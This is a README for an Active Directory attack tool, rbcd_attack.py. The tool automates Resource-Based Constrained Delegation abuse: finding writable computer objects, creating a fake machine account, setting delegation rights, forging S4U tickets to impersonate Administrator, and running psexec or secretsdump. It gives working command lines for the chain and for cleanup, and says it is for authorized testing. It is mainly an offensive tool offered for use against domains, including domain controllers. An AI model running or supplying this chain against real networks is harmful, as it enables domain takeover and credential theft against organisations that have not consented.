# rbcd_attack

**Automated Resource-Based Constrained Delegation (RBCD) attack chain with BloodyAD-powered target auto-discovery.**

Takes domain credentials and a DC IP, finds computers you can write to, and walks the full RBCD chain — from machine account creation through S4U ticket request to post-exploitation — step by step.

## Requirements

- **Kali Linux** (or any Linux with the tools below)
- [Impacket](https://github.com/fortra/impacket) — `addcomputer`, `rbcd`, `getST`, `psexec`, `wmiexec`, `smbexec`, `secretsdump`
- [NetExec (nxc)](https://github.com/Penntest-Tools/NetExec) — LDAP delegation enumeration
- [BloodyAD](https://github.com/CravateRouge/bloodyAD) — ACL-based target discovery (auto-installed if missing)
- Python 3.10+

## Quick Start

```bash
# Minimal — auto-discover targets, print commands only:
python3 rbcd_attack.py --dc-ip 10.0.0.1 --domain corp.local \
    -u jsmith -p 'P@ssw0rd'

# Execute mode — runs the attack chain interactively:
python3 rbcd_attack.py --dc-ip 10.0.0.1 --domain corp.local \
    -u jsmith -p 'P@ssw0rd' --execute

# Skip discovery — specify the target directly:
python3 rbcd_attack.py --dc-ip 10.0.0.1 --domain corp.local \
    -u jsmith -p 'P@ssw0rd' --target-computer 'DC01$' --execute
```

## How It Works

The script automates a 6-step attack chain:

| Step | Action | Tool |
|------|--------|------|
| **0** | Auto-discover writable computer objects via ACL scan | BloodyAD |
| **1** | Enumerate existing delegation in the domain | NetExec (`--find-delegation`, `--trusted-for-delegation`) |
| **2** | Create a machine account (requires MAQ > 0) | `impacket-addcomputer` (LDAPS method for SPNs) |
| **3** | Write `msDS-AllowedToActOnBehalfOfOtherIdentity` on target | `impacket-rbcd` |
| **4** | Request service ticket via S4U2Self + S4U2Proxy | `impacket-getST` |
| **5** | Use the ticket for post-exploitation | `impacket-psexec/wmiexec/smbexec/secretsdump` |
| **6** | Cleanup — flush RBCD attribute and delete machine account | `impacket-rbcd` + `impacket-addcomputer` |

If RBCD is already configured on the target (detected in Step 1), steps 2 and 3 are skipped automatically.

## CLI Options

```
  --dc-ip             Domain controller IP (required)
  --domain            Domain name, e.g. corp.local (required)
  -u, --username      Domain username (required)
  -p, --password      Domain password (required)
  --target-computer   Target computer (e.g. DC01$). Omit to auto-discover.
  --fake-computer     Machine account name to create (default: FAKEPC$)
  --fake-password     Password for the fake machine account (default: FakePass123!)
  --impersonate       User to impersonate (default: Administrator)
  --execute           Run commands interactively (default: print only)
  --version           Show version and exit
```

## Modes

**Print mode** (default) — shows all commands without running them. Good for review, learning, or copy-pasting into your own terminal.

**Execute mode** (`--execute`) — runs each step interactively with pause-between-steps. Steps 5 (post-exploitation) and 6 (cleanup) are always printed, never auto-executed, so you stay in control.

## Auto-Discovery

When `--target-computer` is omitted, the script uses BloodyAD to find computer objects where your user has dangerous ACL rights:

- **GenericAll** — full control
- **GenericWrite** — can modify attributes
- **WriteDacl** — can modify the DACL
- **WriteOwner** — can take ownership

The scan runs:
```
bloodyad --host <DC> -d <domain> -u <user> -p <pass> --json \
    get writable --otype COMPUTER --right WRITE --detail
```

Results are presented as a numbered menu. Domain Controllers are tagged `[DC]`. Deleted objects (AD Recycle Bin tombstones) are filtered out automatically.

If BloodyAD isn't installed, the script offers to download it (git clone to `/opt/bloodyAD` or pip install).

## Attack Prerequisites

For the RBCD attack to work, you need:

1. **Write access** to a computer object's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute (GenericAll, GenericWrite, WriteDacl, or WriteOwner)
2. **Machine Account Quota** > 0 (`ms-DS-MachineAccountQuota`, default is 10) — to create the fake machine account
3. **DNS resolution** — the target FQDN must resolve to the DC IP. If not, add it to `/etc/hosts`

## Example Output

```
  [*] rbcd_attack.py v0.9

======================================================================
  RBCD Target Auto-Discovery (BloodyAD ACL Check)
======================================================================
  Using: bloodyad
  Searching for computer objects writable by 'jsmith'...

  [+] Found 3 writable computer object(s).

  ============================================================
  Discovered 3 RBCD-eligible target(s):

    [1] DC01$                     WRITE (362 attrs) [DC]
    [2] FILESERVER$               WRITE (362 attrs)
    [3] WORKSTATION01$            WRITE (362 attrs)

  Select target [1-3] (or 'q' to quit):
```

## Cleanup

After a successful attack, clean up the artifacts:

```bash
# Remove the RBCD attribute from the target
impacket-rbcd -delegate-to '<TARGET$>' -delegate-from 'FAKEPC$' \
    -dc-ip <DC_IP> -action flush '<DOMAIN>/<USER>:<PASSWORD>'

# Delete the machine account (requires admin)
impacket-addcomputer -computer-name 'FAKEPC$' \
    -dc-ip <DC_IP> -delete '<DOMAIN>/<USER>:<PASSWORD>'
```

## Notes

- The `-method LDAPS` flag on `impacket-addcomputer` ensures the machine account gets SPNs registered, which S4U requires. Without it, the S4U2Self step will fail.
- The `impacket-getST` command uses `sudo` to avoid permission issues when writing the `.ccache` ticket file.
- The `ERROR_DEPENDENT_SERVICES_RUNNING` error from `secretsdump` when stopping RemoteRegistry is a known Impacket bug — cosmetic only, the hash dump still works.
- Color output is auto-disabled when stdout is not a terminal (piping to a file, etc.).

## License

For authorized security testing and educational use only.
